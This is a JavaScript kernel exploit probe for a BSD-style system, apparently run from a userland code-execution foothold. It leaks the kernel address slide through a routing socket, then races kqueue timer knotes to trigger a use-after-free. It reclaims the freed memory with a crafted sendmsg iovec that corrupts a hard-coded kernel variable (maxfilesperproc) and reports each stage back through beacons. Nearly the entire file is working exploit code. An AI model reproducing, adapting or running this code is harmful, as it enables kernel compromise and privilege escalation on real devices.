// probe387 — same-burst diagnosis; calibration uses a 50 ms offset so no
// timers fire and the next pivot is not contaminated by stale tasks.
//
// burst -> close -> sendmsg holds the 112-byte iovec chunk for only 5 ms ->
// arm kqD with 64 x 99s knotes (reclaims the just-freed head hook) -> poll.
//
//   * write landed during the hold  -> poll(129) EINVAL (maxfilesperproc=128)
//   * head hook still pending at armD -> some kqD knote activates (pollD > 0),
//     proving the hook was pending but our 5 ms hold ended too early
//   * pollD = 0 and no EINVAL -> the burst had no backlog this boot
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 900, M = 64, BASE_NS = 100000, CAL_NS = 200000, CAL_OFF_NS = 50000000;
const P387_SOL_SOCKET = 0xffff, P387_SO_SNDBUF = 0x1001, P387_SO_SNDTIMEO = 0x1005, P387_MSG_DONTWAIT = 0x80;
const P387_SCG = 0xffffffff83b5c310n, P387_RET180 = 0xffffffff80d08650n;
const P387_THUNK0 = 0xffffffff80472868n, P387_MAXF0 = 0xffffffff83b60428n;
const P387_BIG = 129, P387_VAL = 128;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, pbig = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, kqD = -1, rtmFd = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P387_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, post129 = -2, post129e = -1, pollD = -2, late129 = -2, late129e = -1, pollD2 = -2;
let armC = -2, closeC = -2, sendC = -2, sendE = -1, armD = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_OFF_NS + CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P387_THUNK0 + P387_SLIDE;
  const target = P387_MAXF0 + P387_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P387_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P387_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16); pbig = malloc(P387_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 5000000n); // 5 ms hold
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P387_SOL_SOCKET, P387_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P387_SOL_SOCKET, P387_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P387_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' });
    plan.push({ rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' });
    plan.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P387_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); buildIov();
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' },
      { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P387_BIG, 0], tag: 'post129' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P387_BIG, 0], tag: 'late129' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]); rtmFd = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[14]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P387_SCG, s2 = b - P387_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P387_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P387L', `recv=${rtmRecv}|slide=0x${P387_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P387L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P387CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    armC = num(v[1]); closeC = num(v[2]); sendC = num(v[3]); armD = num(v[4]);
    const ep = v[5]; if (ep !== null && ep !== undefined) sendE = errnoAt(ep);
    beacon('P387B', `armC=${armC}|closeC=${closeC}|send=${sendC}/${sendE}|armD=${armD}|a=${aNs.toFixed(1)}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]); pollD = num(v[2]);
    const ep = v[3]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P387P', `post129=${post129}/${post129e}|pollD=${pollD}`);
    return false;
  }
  late129 = num(v[1]); pollD2 = num(v[2]);
  const ep = v[3]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P387LATE', `late129=${late129}/${late129e}|pollD2=${pollD2}`);
  return false;
}
function poc_finish() {
  beacon('P387', `slide=0x${P387_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|send=${sendC}/${sendE}|post129=${post129}/${post129e}|pollD=${pollD}/${pollD2}|late=${late129}/${late129e}`);
}
